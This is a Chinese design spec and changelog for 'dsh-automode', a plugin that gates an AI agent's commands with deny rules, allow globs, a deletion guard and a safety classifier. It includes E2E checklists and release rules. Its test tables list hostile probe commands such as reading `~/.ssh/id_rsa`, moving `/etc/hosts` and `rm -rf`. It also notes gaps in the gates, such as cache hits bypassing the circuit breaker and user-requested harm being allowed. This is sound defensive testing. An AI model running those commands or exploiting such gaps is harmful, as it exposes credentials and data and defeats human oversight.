  `decideAuto` 的缓存检查（`index.ts` 缓存 ALLOW 分支）**早于**熔断器检查，所以跳闸窗口内、与跳闸前已被判定 ALLOW 的调用完全同签名的调用仍返回 `allowed-once`；新建调用（缓存 miss）才走人工。属既有顺序问题，非本次改动引入。
- **`DEFAULT_ALLOW` 里 `mkdir *` / `trash *` 这类前缀 glob 的**真实作用面**（2026-09-16 记录；**措辞已按实测更正**，**未改默认值**）：allow 频带对**非复合**命令按前缀匹配，命中即让 **pre-execute 门**放行（默认表含 `mkdir *`、`echo *`、`trash *`、`ls*`、`date*` 等，deny 频带仍最先跑）。
  - **实测更正**（此前本条写成「不经 allowPath 也不经分类器」，不准确）：allow 频带只跳过**门**这一层，**不跳过 approval 瀑布**——`decideAuto` 不看 allow 频带。复现：`mkdir -p ~/Documents/newdir` + `danger-full-access` → 门记 `matched allow glob /^mkdir .*$/` 并 `NEXT`，但 approval 路径仍跑分类器（无路由时 fail-closed `rejected`）。
  - **因此真实含义**是：需要**提权**的这类单命令仍会被分类器看到；只有**不需要提权**（沙箱自己就放行）时才完全不审查——而那与 in-tree / 沙箱自身的信任面重合。**残余面**仅是「宽前缀（任意参数）换掉了门这一层」，不含静默越权。改默认表属「参数/行为默认值」变更，需用户确认后再动。**用户决定（2026-09-16）：保持现状**（不收紧 `DEFAULT_ALLOW`）。

## 项目治理规范（对齐行业惯例，2026-09-12）

> **面向 agent 的入口文档是仓库根 `AGENTS.md`**（2026-09-23 新增）：它把本节的治理闸门、
> 硬约束与发布流程压缩成随仓库走的常驻指引。**两者冲突时以本 spec 为准**——spec 是设计真相，
> AGENTS.md 是它的操作摘要。

**Changelog（Keep a Changelog）**
- **★ 双语布局（2026-09-16 用户明确）**：**单文件**，**上半部分英文、下半部分中文**（两个语言半区，`---` 分隔；`# Changelog` / `# 更新日志（Changelog）`）。**不按版本把中英交错**（曾试过，用户否决）——中英各自成半区，保持现状即可。
- 顶部常驻 `## [Unreleased]` 段持续跟踪变更；发布时把 Unreleased 内容移入带日期的版本段（`## [x.y.z] - YYYY-MM-DD`，ISO 日期、新版在前）。
- 变更按固定六类分组：`Added / Changed / Deprecated / Removed / Fixed / Security`（安全条目带头 CVE）；不新增第七类。
- 版本标题链接到 compare diff；撤回版本标 `[YANKED]`；changelog 给人类 curated，不是 commit log 转储。
- **★ 简洁优先（2026-09-16 用户要求）**：条目**写给使用者**，只答「变化了什么、对他意味着什么」。
  **不要写工作过程**——验证/复现步骤、日志与审计证据、测试条数与断言清单、review 轮次与
  发现顺序、内部函数名/文件名、修复的推导过程，一律不进 CHANGELOG（那些属于 spec 与 commit）。
  每条尽量一句到两句；同类修改合并成一条，不逐项展开。**判断标准**：使用者读完知道「要不要升级、
  升级后行为哪里不同」即够。

**Commit（Conventional Commits 1.0）**
- `<type>[scope]: desc`（body/footer 可选）；`fix`→PATCH、`feat`→MINOR、`BREAKING CHANGE:`（或 type 后 `!`）→MAJOR。
- 类型：feat/fix/docs/ci/chore/refactor/perf/test 等；footer 用 git trailer（如 `Co-authored-by:`）。

**Release notes（GitHub 惯例）**
- **★ 必须双语（2026-09-16 用户发现缺中文）**：抽取 CHANGELOG 的**两个半区**（英文 + 中文，`---` 分隔）。抽取逻辑**只此一份** = `scripts/release-notes.mjs`（`npm run release:notes`），**workflow 与任何手动刷新都调它**——不要另写切片脚本。`npm test` 断言「当前版本抽出的 notes 同时含中英两组标题」钉死这一类回归（v0.15.3 曾因手工切片落在英文半区，Release 页一度 EN-only）。
- 正文用**裸 `@username`**（不用 markdown 链接）——GitHub 自动渲染 Contributors 头像列表。
- 结构：Highlights（用户可见变化）→ 各变更 `by @user` 归因 → New Contributors（首次贡献者单列）→ Contributors/Community。
- 归因措辞用 `by @user`，不用 "Thanks @user"。

**隐私门禁（commit 前，2026-09-16）**
- **历史不可撤销**：本机路径/用户名一旦进入 commit，就永久留在公开历史里——**后一个「中性化」commit 抹不掉它**（实例：本仓库 v0.15.3 时 `/Users/<user>` 已存在于 **8 个历史 commit**，`a75a7f3` 只改了工作树，旧 commit 照旧可见）。
- **因此检查必须在 commit 之前**：`scripts/privacy-check.mjs`（`npm run check:privacy`）扫描 tracked 文件里的 `$HOME` 绝对路径、用户名、主机名；`.githooks/pre-commit` 以 `--staged` 在同一道闸上拦截（每 clone 启用一次：`git config core.hooksPath .githooks`）；`npm test` 另有一条断言**直接扫 tracked 树**，不依赖 hook 是否启用。
- **写文档时的纪律**：不要把含本机绝对路径的**原始输出**粘进 spec/README/CHANGELOG（真机证据改写为 `~`、`/Users/<user>` 或占位符）；发布前的 `git grep` 只是兜底，不是主防线。
- **已知盲点（2026-09-23）**：本闸扫的是 **`$HOME` 绝对路径 / 用户名 / 主机名**，所以**相对形式的 link 条目会漏过**——实例：`package-lock.json` 曾把 `@deepseek-ai/schemastery` 记成指向本机全局 npm 布局的**相对** link，不含绝对路径却同样把仓库绑死在本机（clone 后 `npm ci` 断链；已修）。**改 lockfile / 依赖声明时人工核对 `"link": true` 与含 `../` 的 `resolved`。**

**E2E 门禁（commit 前，且必须独立实例，2026-09-23 用户明确）**
- **顺序固定**：`写代码 → 独立模型家族 review → 按 review 修正 → 端到端验证（绿）→ commit → push`。**E2E 没过不许 commit**——smoke 全绿只证明「你断言到的那一层」是对的，不等于改动可用。
- **E2E 的定义**：在**真实运行环境**里把插件跑起来、走一遍真实路径、**读回真实产物**（会话日志 / `decisions.jsonl` / 模型可见的完整输出文本）。只跑 mock/fixture 的 smoke 不算 E2E；「跑了真实代码路径的离线探针」也不算真机 E2E，**不许把它说成真机验证**。
- **必须独立实例**：**不要用当前在用的实例**（正在服务的 `web` profile、承载会话的运行时）验证——结果不可信（很可能加载的是旧版，误判为「验证通过」）且会污染正在做的事。做法：`DSH_HOME=/tmp/<隔离目录>` + 独立 profile（bundle 列表 + 独立 `cordis.patch.yml`）+ 独立数据目录，用完清理。
- **红绿对照**：能构造失败面就构造——同一隔离环境先复现**旧版失败**（红），再验证**新版通过**（绿）；只看绿无法排除「这个问题本来就复现不出来」。
- **边界如实落文档**：spec 与对外回复都要写清「哪些层是活体 E2E、哪些层只是代码路径/离线验证」，未验证的部分显式标注为未验证。

**「完整 E2E」= 按下面的覆盖清单跑，而不是「跑通与本次改动相关的那一条路径」（2026-09-23 用户追问后定）**

背景：v0.15.4 的活体 E2E 只覆盖了 `/auto` 一条注入链。原因是当时**没有「完整」的可执行定义**，靠临场按「要证明的断言」圈范围——这不够。清单把「完整」钉死，避免下次再用判断代替覆盖。

**A. 每次发版必跑的活体链（独立实例，逐条留证据）**
| # | 链 | 通过判据 | 证据来源 |
|---|---|---|---|
| A1 | 加载 | `--dump-config` 含 `- id: auto-mode` 与本插件 preset；运行期 `event:boot` 落审计 | 配置输出 + `decisions.jsonl` |
| A2 | 进入 auto mode | `/auto` 命令返回成功，注入**落库**且会话可重开 | 会话日志 |
| A3 | deny 拦下 | 目标动作**未执行**（文件未被创建/未被移动）+ 审计留下 deny 记录（含命中原因） | `decisions.jsonl` + 目标侧核对 |
| A4 | 白名单提权桥接 | 白名单内、workspace 外：`curated allowPath` → `approval-bridge` → `allowed-once`，**零分类器、零人工** | `decisions.jsonl` |
| A5 | 会话格式兼容 | `npm run test:v4` PASS（真实历史重开 + 注入标识归一 + 退役形态红对照） | 脚本输出 |
| A6 | 删除守卫拦下（v0.18.0 起必跑） | 工作区内 `rm -rf <临时目录>` **未执行**（目录仍在）+ 审计留 `pre-execute-deny` 且 detail 标明删除守卫；红对照：旧版同命令执行成功且零记录 | `decisions.jsonl` + 目标侧核对 |
| A7 | 子会话继承（v0.18.0 起必跑） | auto-mode 会话派生的子会话发起 `rm -rf` **被拦**，且 `decisions.jsonl` 同时有 `pre-execute-inherited` 与 `pre-execute-deny`；红对照：旧版子会话零记录、命令执行成功 | `decisions.jsonl` + 目标侧核对 |

**B. 可用结构断言替代（必须写明理由；改动触及其逻辑时升格为必跑）**
- **审批路径的解释注入**（`decideAuto` 判 reject 时的注入）：2026-09-23 实测**造不出来**——「让模型去做坏事」这种提示**本身就是用户请求**，分类器按「用户是最终决断者」放行（实测 `/usr/local/etc` 写入被判 `pre-execute-allow` + `allowed-once`）。该注入只在「gate 放行到审批 + 缓存未命中 + 判 reject」三条件同时成立时可达 ⇒ **结构性替代**（同一 `AUTO_MODE_SOURCE` + 同一 `agent.inject` + smoke 的 7 处调用点断言）；要活体触发得构造「非用户请求」的注入式场景。
- **熔断跳闸注入**：需 3 次连续 deny（3× 真实模型调用，且判准不准不确定）；它与上条共用同一 `AUTO_MODE_SOURCE` 与同一 `agent.inject`，smoke 有 src+lib 双查的结构断言覆盖全部 7 个调用点 ⇒ **替代**。若改到 `breaker.ts` 或跳闸分支 → **必跑**。
- **权限事实的另一条探测分支**（`0.1.0-rc.6–0.1.4.x` 事件日志 vs `≥0.1.5-rc.1` 投影）：活体一次只能跑一个宿主版本 ⇒ 另一分支用 smoke 的两个 fixture（`legacyEvents` / `projections` 开关）替代。
- **非 auto-mode 会话不干预**：smoke 断言替代；但改动触及门控条件时必须活体跑一次（防「一直不生效」的静默失败）。**v0.18.0 已升格并跑过**（门控入口从「preset 检查」改成 `autoModeCoverage`，属触及门控条件）：隔离实例里不执行 `/auto` 的驱动回合，会话 preset 为 `workspace-write`，`decisions.jsonl` 除 `event:boot` 外**零记录**，工具错误文本是宿主沙箱的（`sandbox mode "workspace-write" is requested but no sandbox backend is usable…`）而不是 `dsh-automode denied …` ⇒ 插件确实没有介入。**边界**：该宿主 workspace-write 沙箱后端不可用，命令本身跑不起来，因此「rm 在非 auto-mode 下会正常执行」这一层没证到（改 `defaultPreset: danger-full-access` 也没生效，preset 仍为 workspace-write）；本项证据是「插件零记录 + 无插件拒绝文本」，不是「命令执行成功」。

**C. 按改动触达面追加**
- 触及分类器 prompt / 预筛 ⇒ 真实模型判定对照（历史上用 5/5 复现法）。
- 触及信任证明 / 写目标提取 ⇒ `npm run test:pathtrust` + 至少一条**真机**复合命令。
- 触及系统提示 / 注入文案 ⇒ 按「E2E 验证审计规则」通读**模型实际看到的完整输出**。
- 触及会话格式 / 来源标识 ⇒ A5 必跑，且优先用**真实历史**（本机历史会话）而非构造样本。

**D. 记录与判定**
- 每次发版在 spec 记一张结果表：每条链 ✅ / 未跑 + 原因；**未跑项必须显式标注，不得默认没问题**。
- 有 A 类未跑 ⇒ **不得 commit/push**，除非用户明确同意并记录在案。
- 替代（B 类）必须在结果表里写明「用哪条断言替代、为什么」。

**★ 一体机（2026-09-28 起）：`scripts/e2e-isolated-home.sh` + `scripts/e2e-drive/`**

上面的手工配方已被脚本化，**一次搭好、之后自助**（密钥那一步除外，见下）：

```bash
scripts/e2e-isolated-home.sh setup --with-driver   # 建 ~/.dsh-e2e/：clonefile 克隆在用 profile + 写独立 profile + 挂驱动
scripts/e2e-isolated-home.sh key-link              # 打印**唯一需要人工执行**的那一行（借模型密钥）
scripts/e2e-isolated-home.sh doctor                # 预检：home/DSH_HOME/插件可解析/auto-mode 行/密钥是否就位
E2E_PROMPT='…' scripts/e2e-isolated-home.sh launch -- --port 3311 --no-open
scripts/e2e-isolated-home.sh reset                 # 清 sessions + 审计记录，保留 home
```

- **持久化而非每次重建**：`~/.dsh-e2e/`（`DSH_E2E_HOME` 可覆盖）常驻，`reset` 只清会话与审计轨迹。
- **密钥那一步为什么必须由人做**：读/拷密钥材料在本插件**硬底线**上，**用户授权也不放行**——2026-09-28 代拷被自己的闸门
  拒了两次（`classifier:unsafe`），最终由用户在 auto mode 之外完成。脚本因此改为**只打印**那一行；用的是**软链**（不复制、
  store 保持 0600、`reset` 也不会删到真密钥）。
- **`scripts/e2e-drive/`（dev-only，不进 npm 包）**：真宿主里造 agent、跑真 `/auto`、发**一个真回合**、把**活体
  `deriveMessages()`** 与插件函数在该消息上的输出写进 `E2E_OUT`；`E2E_OLD_LIB=<上一版 lib 目录>` 给同一份活体消息跑**红对照**；
  `E2E_ASK_ANSWER` 注册 agent 作用域的 `user-questions` 应答器并挂**宿主真实** `ask_user_question` 工具。四个"只有真机才会暴露"的
  坑（`agentOptions` 不给就没有 model / 工具在 agent-preset realm / 瀑布是 agent-scoped / 回合外审批被宿主拒绝）都写在
  `skills/dsh-isolated-e2e-harness.md`。

**手工配方（2026-09-23 首次跑通，dsh `0.1.7-alpha.2` 实测；脚本的前身）**
1. **装目标版本的 CLI 树**（含 shipped bundles，不必碰全局安装）：`npm install --prefix /tmp/<cli> @deepseek-ai/dsh@<ver>`。
2. **建独立 home 与 profile**：`HOME=/tmp/<home>` **且** `DSH_HOME=/tmp/<home>/.dsh` —— **两个都要设**：会话/凭据按 `DSH_HOME` 找，但本插件的审计日志走 `homedir()`（`~/.dsh/auto-mode/decisions.jsonl`），**只设 `DSH_HOME` 会把测试记录写进用户真实的审计日志**（2026-09-23 首次活体跑时实际发生过）。隔离后所有状态（sessions / decisions.jsonl / 凭据）都落在同一个临时目录下。`profiles/<name>/package.json` 的 `dsh.profile.bundles` = `@deepseek-ai/dsh-base` + `@deepseek-ai/dsh-headless` + 本插件，`node_modules/@log.li/dsh-automode` 指向本仓库（**link 安装，改源码即生效**）；`cordis.patch.yml` 里 `insert` 一个**驱动插件**。
3. **驱动插件走真实命令路径**：`ctx.commands.execute(agent, '/auto', [], signal)`（与客户端敲 `/auto` 同一条 → 同一个 `writeAutoMode`），**不要伪造注入**；`headless` 不执行 `/` 命令（当成普通消息发给模型），所以必须用驱动而不是把 `/auto` 当任务文本。
4. **凭据**：`DSH_HOME` 就是凭据查找根，隔离 home 需自带一份（用完 `trash` 清掉）；本机无 ollama 时别无零密钥路径。
5. **先验组装**：`--dump-config` 里确认 `- id: auto-mode` 与本插件的 preset 都在（这一步不需要凭据）。
6. **跑真回合**：`DSH_HOME=… node <cli>/lib/bin.js --profile <name> "reply with the single word READY"`。
7. **读回真实产物**：`$DSH_HOME/sessions/**/session.v4.jsonl.zstd`（会话头 `version: 4`）里找 `agent/inbox/spliced` / `user/message` 的 `source.kind`。
8. **红绿对照**：只需换 `node_modules/@log.li/dsh-automode` 的指向——① npm 已发布版（用户真实升级路径）② **只把 `lib/sources.js` 的 kind 回退**的仓库副本（变量单一，证明失败只由该 kind 引起）③ 本版。注意放在 profile 外的 tarball 会因 peer 解析失败而「import failed」，那是**搭法假象**，不是兼容性证据。

**Contributors 与致谢（All Contributors 精神）**
- `package.json contributors` = 代码/方法实际贡献者（包作者元数据）。
- issue 报告（🐛）、文档（📖）、review（👀）等角色进 README Contributors 表（角色 emoji），与代码作者分开。
- 致谢（Release/CHANGELOG 的 Thanks）可点名 issue 报告者，但不计入 package.json contributor。

## 发布流程（维护者，2026-09-12 起 Actions 自动化）

1. **打 tag 前：CHANGELOG（双语单文件，**上半英文/下半中文两个半区，两半都要改**）该版本条目先把 `— unreleased` 改为发布日期**（发布即定稿，避免 tarball/Release notes 残留 unreleased；已发布包的快照不可改）。版本号就绪 + CHANGELOG 更新后：`git tag -a vX.Y.Z -m "..." && git push origin vX.Y.Z`（push tag 即触发 `.github/workflows/release.yml`；或 `workflow_dispatch` 手动跑当前 package.json 版本）。
2. **PR CI（`.github/workflows/ci.yml`）与发布（`.github/workflows/release.yml`）职责分离**：
   - `ci.yml` 在 `pull_request`（目标 `main`）与 `push`（`main`）上用 Node 24 + `npm ci`（`package-lock.json` 锁定 `devDependencies` 与公共 npm 上的 `@deepseek-ai/*@0.1.0-rc.8`）运行自包含门禁：`check:privacy`、`typecheck`、`build` + `lib/` 同步断言（`git status --porcelain lib/` 为空）、`test`、`test:flow`、`test:pathtrust`、`test:defaults`、`release:notes`；依赖本机 DSH 宿主/会话日志/实时模型路由的 `test:compose`、`test:v4`、`test:intent`、`test:e2e` 仍在本地执行。
   - `release.yml` 刻意不装依赖、不跑构建/测试（直接消费随 git 提交的 `lib/`）→ 只**断言产物存在**（`lib/index.js` + `CHANGELOG.md`）→ `npm publish --provenance --ignore-scripts`（`--ignore-scripts` 跳过 `prepublishOnly` 的 `tsc`，否则缺 `@types/node` 会 TS2688）→ 自动创建/更新 GitHub Release（notes 由 `scripts/release-notes.mjs` 抽取，双语）。
3. **npm 认证 = Trusted Publishing（OIDC）**：workflow 靠 `id-token: write`，**不设** `NODE_AUTH_TOKEN`/`registry-url`（设了会退回 token 认证或 `E404`；Node 24 是 `npm ≥ 11.5.1` 的前提）。**因此发版前置门禁**：`npm run build` 后 `lib/` 入库 + `ci.yml` 绿 + 本机 `npm test`（含 `smoke.test.mjs` peer-range 门禁 + 补丁自测 + `workflow-guard.test.mjs` 双标签矩阵与预发布门禁）及宿主相关 E2E（见上「E2E 门禁」）+ 独立模型家族 review + CHANGELOG 两半定稿。
4. 发布前按全局规则完成 code review 后 push tag（流程见全局规则，措辞不落本公开文档）。
5. **★ 发布后必做：issue 闭环（2026-11-04 补入 SOP）**——「发布完成」= 产物上线 **且** 对应 issue 已回复并关闭 **且** 贡献者已登记，三者缺一不算完成：
   - 发布前先 `gh issue list --state open`，确认本次改动对应哪条 issue，并把它的验收要点落到 E2E 证据表；
   - 在 issue 里回复：确认成立 / 逐条核实报告者的根因 / 修了什么 / 证据 / **仍未覆盖的边界** / 版本号（用报告者的语言）；
   - 关闭：`gh issue close <n> --reason completed`，或 commit/tag 说明写 `Fixes #<n>`——**`Refs #<n>` 不会关闭**（v0.18.0 漏掉的正是这一步）；
   - 贡献者登记进 README 中英 Contributors 表（bug 报告 / 根因分析同样计入）；
   - 宿主侧根因要写明归属（如 `dsh-subagent` 只传播内建预设身份），避免报告者误判为自己配置问题。
   **验收**：`npm test` 断言 AGENTS.md 与本节都保留该步骤的关键词，防止文档被悄悄删掉。
6. **★ 发布前必做：语义/行为变化 → 逐段重读 README 与 CHANGELOG**（不能只改「我记得动过的那几处」）。
   2026-09-12 v0.15.1 就因此把**旧政策表述**随包发出（README 仍写 `risk-based`/`stays forbidden`，
   CHANGELOG 的 0.15.1 段仍写「底线不变：仍然不能仅凭用户请求获得许可」）。现已加**机械守卫**：
   `npm test` 会断言 README 中英不含被取代的政策措辞、且都写明「用户是最终决断者 / 硬底线 /
   double-check 流程」，并断言 **CHANGELOG 当前版本段**不含被取代的底线句。
   教训：**能被测试卡住的，就不要靠记忆**；发布流程必须有一道「文档描述 == 当前行为」的机械关卡。
7. **★ peerDependencies 扩界必过双模式 semver 门禁（v0.18.2 / issue #7）**：每次放宽 `@deepseek-ai/dsh-*` peer 范围到新 minor/major 线时，必须附带该线预发布下界分支（如 `|| >=0.3.0-alpha.1 <0.4.0-0`、`|| >=0.4.0-alpha.1 <0.5.0-0`），并在发布前通过 `npm test`（`smoke.test.mjs` 对全部 7 个 peer + `cordis` / `schemastery` 的默认 `semver.satisfies` + `{ includePrerelease: true }` 双模式断言）。

## 变更历史

### 未发布草稿（`verify-0-4-0` / `0.4.0-rc.2` 复核）：rc.2 兼容确认、文档同步、待合并发版

- **结论**：`@deepseek-ai/dsh@0.4.0-rc.2`（`next`）与当前版本完全兼容，无新破坏；README 中英兼容性矩阵补上 `0.4.0-rc.2`，保留 emoji 开场钩子。稳定版 `0.19.0` 按 owner 决策发至 `latest`。
- **验证边界**：canary `detect` / `peer` / `install` / `verify`（9/9）、全部 12 条仓库门禁、0.3.x 基线、真实模型回合与 `test:e2e`（临时 env-only 凭据的已配置 E2E 网关）、真浏览器 UI 交互全绿，零 SKIP。
- **待办**：跨家族独立 review → 合并 main → 打 `v0.19.0` 发布；未 merge / push / tag / publish。

### 未发布草稿（`feat/canary-auto-close`）：canary 恢复变绿自动关闭 tracking issue

- **决策（Logan 批准）**：取消「恢复变绿保留 open 等人工决定」，改为自动闭环——变红创建按标签隔离的 open issue；恢复变绿时发一次含 `tag` / `version` 的恢复评论，更新 title 与 body 的 `dsh-canary-state` marker，并执行 `gh issue close`。后续持续变绿且无 open issue 时静默；同版本或新版本再次变红则新建 issue，不复用已关闭 issue。
- **实现与门禁**：`.github/scripts/dsh-alpha-canary.mjs` 的 `syncIssue` 删除 `alreadyClosed` 去重并在恢复路径关闭；`scripts/workflow-guard.test.mjs` 新增 stub `gh` + `--dry-run` 生命周期回归（red→green close、green→green silent、同/新版本再变红、alpha/next 隔离、dry-run）与 `issues: write` 权限断言；README(en/zh) 同步一句话。若 `close` 偶发失败，下一次变绿只补关、不重发评论。已验：`actionlint`、`node --check`、`npm test`、`npm run check:privacy`；未写 GitHub，待跨家族独立 review 后推进。

### 未发布草稿（`feat/dsh-0.4-compat`，关联 issue #10）：适配 `@deepseek-ai/dsh@0.4.0-rc.1`，兼顾 0.3.x 双兼容

- **根因**：`0.4.0-alpha.1` 从 `ContentBlockMap` 移除 `tool-result`、移除 `effectivePermissionPreset` / `effectiveSandboxMode` / `effectiveApprovalPolicy` 导出，并把 `agent/created` 监听器签名收紧为 `undefined | Promise<undefined>`；同时 7 条 `dsh-*` peer 上界 `<0.4.0-0` 会令宿主拒绝整个 bundle，cordis / schemastery 的核心依赖也升级到预发布线。
- **改动**：
  - `src/classifier.ts`：本地声明 legacy `tool-result` 块并经 `unknown` 安全收窄，保留 0.3.x 双信封读取与全部判定逻辑；`src/index.ts`：`agent/created` 监听器末尾显式 `return undefined;`（保持同步完成，不等待 `agent.whenIdle()`）。
  - `package.json`：7 条 `dsh-*` peer 追加 `|| >=0.4.0-alpha.1 <0.5.0-0`，`cordis` 追加 `|| >=4.2.2-alpha.1 <5`，`schemastery` 追加 `|| >=3.20.2-alpha.1 <4`；不 bump version、不发布。
  - 测试夹具（`smoke.test.mjs`、`bridge-flow-check.mjs`、`e2e-path-trust.mjs`、`e2e-defaults-bands.mjs`）：模拟旧内核时按实装导出决定断言，0.4 无 legacy fold 导出则由夹具注入事件折叠的 `sessionProjections`，覆盖面不删；`smoke.test.mjs` peer 门禁扩展为双线与 cordis/schemastery 双模式矩阵，并钉住 patch 线预发布与 `4.0.0-alpha.1` / `5.0.0-alpha.1` 边界。
  - 巡检与发布：`.github/workflows/dsh-alpha-canary.yml` 改为 `alpha` + `next` 双标签矩阵（按标签隔离并发组、沙箱与 tracking issue）；`.github/workflows/release.yml` 对预发布版本加 `--tag next`，避免 `latest` 被 RC 覆盖。
- **验证边界**：基线 `0.3.x`、隔离沙箱 `0.4.0-alpha.1` / `0.4.0-rc.1` 全部门禁绿；隔离真机 `0.4.0-rc.1` web 宿主完成准入、`/auto`、投影、闸门与审批桥接；真实模型回合待补隔离凭据。
- **巡检与发布加固**：`dsh-alpha-canary.yml` 的矩阵在无 `inputs.*` 的 `schedule` 下也必须产出 `["alpha","next"]`（由 `scripts/workflow-guard.test.mjs` 模拟四种情形断言）；`release.yml` 对预发布包加 `--tag next`、对预发布 GitHub Release 加 `--prerelease`（create 另加 `--latest=false`），并校验推送的 `v*` tag 与 `package.json` 版本一致。

### v0.18.3（2026-12-19，issue #8）：保留内置权限模式原生名称 + 安装/启用实时刷新目录

- **触发**：[issue #8](https://github.com/log-li/dsh-automode/issues/8)（@kuchaguangjie 报告安装后 DSH 原有的 `仅可查看 / 工作区内修改 / 完全权限` 被重命名为 `只读 / 请求批准 / 完全放开`，且安装或禁用后均需重启 DSH UI 才生效）。
- **根因（已在独立隔离 DSH `0.3.0-rc.4` 实例实测确认）**：
  1. `cordis.patch.yml` 重述 `- id: permission` 的 `presets` 时为 `read-only` / `workspace-write` / `danger-full-access` 写了硬编码中文 `name` 与 `description`，导致 `option.name !== option.value`，绕过了 `@deepseek-ai/dsh-client-ui-permission-presets` 的 `displayPermissionPreset()` 多语言映射；同时 `auto-mode` 自身的 `description` 也只写了中文，在非中文界面会显示中文。
  2. DSH `PermissionPresetService` 在 `cordis.patch.yml` 触发重建时不会发出 `permission-presets/catalog-changed`，客户端 `PermissionCatalogDirectory` 只监听该事件或 `connection.generation`；且桌面端/非 HMR 环境下 `dsh-plugin-manager` 本身返回 `restart-required`。
- **核心变更**：
  - `cordis.patch.yml`：移除 `read-only`、`workspace-write`、`danger-full-access` 的 `name` 与 `description`，与 `@deepseek-ai/dsh-base/cordis.patch.yml` 对齐；`auto-mode.description` 改为简洁英文描述（`Automatic approval via deterministic rules and a two-stage classifier; fails closed on danger or error.`，保留 `name: Auto mode` 与 `icon`）。
  - `src/index.ts`（并重建 `lib/`）：通过 Cordis `Events` 模块增强类型化 `scope.emit('permission-presets/catalog-changed')`（无 `as unknown` cast），在 `ctx.inject(['permissionPresets'], ...)` 挂载/重建时安全发出目录刷新信号，使启用 HMR 的 `dsh web` 安装/启用即可实时刷新目录；禁用阶段及桌面端/非 HMR 环境仍受宿主架构限制需刷新或重启（已在 README 中英与本 spec 写明）。
  - `scripts/smoke.test.mjs`：新增两条回归测试（以缩进无关的 YAML 解析 + `PermissionPresetService.Config` 校验 `cordis.patch.yml` 内置三项无 `name`/`description` 覆写且 `auto-mode` 为英文描述；校验 `apply()` 在 `permissionPresets` 挂载时发出 `permission-presets/catalog-changed` 的行为与 `src + lib` 结构断言）。
  - `README.md` / `README.zh.md` / `CHANGELOG.md`：按场景统一重启/刷新说明（Desktop/非 HMR 全流程重启；HMR web 安装/启用自动刷新、禁用需刷新或重启），保持 CHANGELOG 用户视角简洁、修正 `README.zh.md` 两处「只读」旧表述，并在 Contributors / Thanks 登记 @kuchaguangjie。
- **独立实例 E2E 与红绿对照（2026-12-19，隔离 `HOME` + `DSH_HOME` 位于 `/tmp`，独立端口 `--port 0 --no-open`，宿主 `@deepseek-ai/dsh@0.3.0-rc.4`，未触碰在用实例与 `:3080`）**：

  | # | 链 | 结果 | 证据（实测输出） |
  |---|---|---|---|
  | A1 | 加载 | ✅ | `--dump-config` 含 `- id: auto-mode` 与 `- id: permission`（内置三项无 `name`/`description`，`auto-mode` 为英文描述）；隔离运行期写入 `boot`（`dsh-automode v0.18.2 active`） |
  | A2 | 进入 auto mode | ✅ | `agents.create` + `commands.execute(agent, '/auto')` 返回 `{kind:'success', text:'Auto mode enabled.'}`；`sessionProjections.stateOf(session,'permissions')` = `{preset:'auto-mode', sandbox:'workspace-write', approval:'ask'}`；`session.readEvents()` 含 `permission/preset{preset:'auto-mode'}` 与 `agent/inbox/spliced`；`sessions.get` 重读通过 |
  | A3 | deny 拦下 | ✅ | `tools/pre-execute` 跑 `cat ~/.ssh/id_rsa` 与 `mv /etc/hosts /tmp/.../a3-should-not-exist` 均返回 `{kind:'deny'}`；目标文件未创建（`existsSync === false`）；`decisions.jsonl` 写两条 `pre-execute-deny`（含命中正则与 `cmd`） |
  | A4 | 白名单提权桥接 | ✅ | `write` 写 `/tmp/.../a4-allow/out.txt` 带 `sandbox_permissions:'danger-full-access'`：`tools/pre-execute` 返回 `{kind:'allow'}`；`approval/request`（下游 `next` 故意返回 `'rejected'`）仍由桥接返回 `'allowed-once'`；`decisions.jsonl` 记录 `pre-execute-allow`（`curated allowPath`）→ `approval-bridge` → `decision allowed-once` |
  | A5 | 会话格式兼容 | ✅ | `DSH_V4_NODE_MODULES=/tmp/…/node_modules npm run test:v4` PASS（189 迁移 · 10 注入归一 · 3 红拒） |
  | A6 | 删除守卫拦下 | ✅ | 工作区内 `rm -rf victim-a6` 经 `tools/pre-execute` 返回 `{kind:'deny'}`（`deletionGuard`）；`<ws>/victim-a6/keep.txt` 仍在盘上；`decisions.jsonl` 写 `pre-execute-deny`（`deletion guard … cmd="rm -rf victim-a6"`） |
  | A7 | 子会话继承 | ✅ | 派生子会话（`parentSession=e2e-i8-parent`, `origin:'subagent'`, `delegationDepth:1`, `preset:null`）：`node -v` 记录 `pre-execute-inherited`；`rm -rf child-victim-a7` 返回 `{kind:'deny'}`、`<ws>/child-victim-a7/keep.txt` 仍在、`decisions.jsonl` 写 `pre-execute-deny … inheritedFrom=e2e-i8-parent` |
  | B | 结构性替代项 | ✅ | 审批拒否注入与熔断跳闸注入（共 7 处 `agent.inject` 与 `AUTO_MODE_SOURCE`）、非 auto-mode 不干预、0.1.x 事件日志分支均沿用 smoke 结构/fixture 断言（本轮未改 `breaker.ts` / `pre-execute.ts` 门控逻辑与 `prompt.ts`） |
  | 红对照 | `5ef9c72`（修复前） | ✅ 复现 | 同一 `0.3.0-rc.4` 隔离实例跑 `git archive 5ef9c72`：① `--dump-config` 出现 `name: 只读`、`catalog()` 内置三项带中文 `name`/`description`，经 `0.3.0-rc.4` `displayPermissionPreset()` 在中文与英文 locale 下均渲染 `["只读","请求批准","完全放开","Auto mode"]`（红）；② 活体 HMR 启停 `setBundleEnabled` 期间 `permission-presets/catalog-changed` 计数为 `0`（红） |
  | 绿对照 | 当前分支工作树 | ✅ 通过 | ① `--dump-config` 与 `catalog()` 内置三项 `name === value`、无 `description`，经 `displayPermissionPreset()` 渲染中文 `["仅可查看","工作区内修改","完全权限","Auto mode"]`、英文 `["Read Only","Workspace Write","Full access","Auto mode"]`；② 活体 HMR 启动与 `setBundleEnabled(…, true)` 各触发 1 次 `permission-presets/catalog-changed`（均带完整 4 项目录），禁用仍为 0 次（与已记录的宿主限制一致） |

- **其余验证**：`npm run typecheck`、`npm run build`（`lib/` 净同步）、`npm test`、`npm run test:flow`、`npm run test:pathtrust`、`npm run test:defaults`、`npm run release:notes`、`npm run check:privacy`、`npm run test:compose` 全通过。
- **未覆盖边界**：未接真实外部 LLM API key 跑真模型推理回合，未对 Desktop `app.asar` 实体重启或浏览器像素点击做端到端交互测试（客户端标签逻辑直接从 `@deepseek-ai/dsh-client-ui-permission-presets@0.3.0-rc.4` 产物核对）。

### 2026-12-14（CI / unreleased）：新增 PR 检查工作流 `.github/workflows/ci.yml`

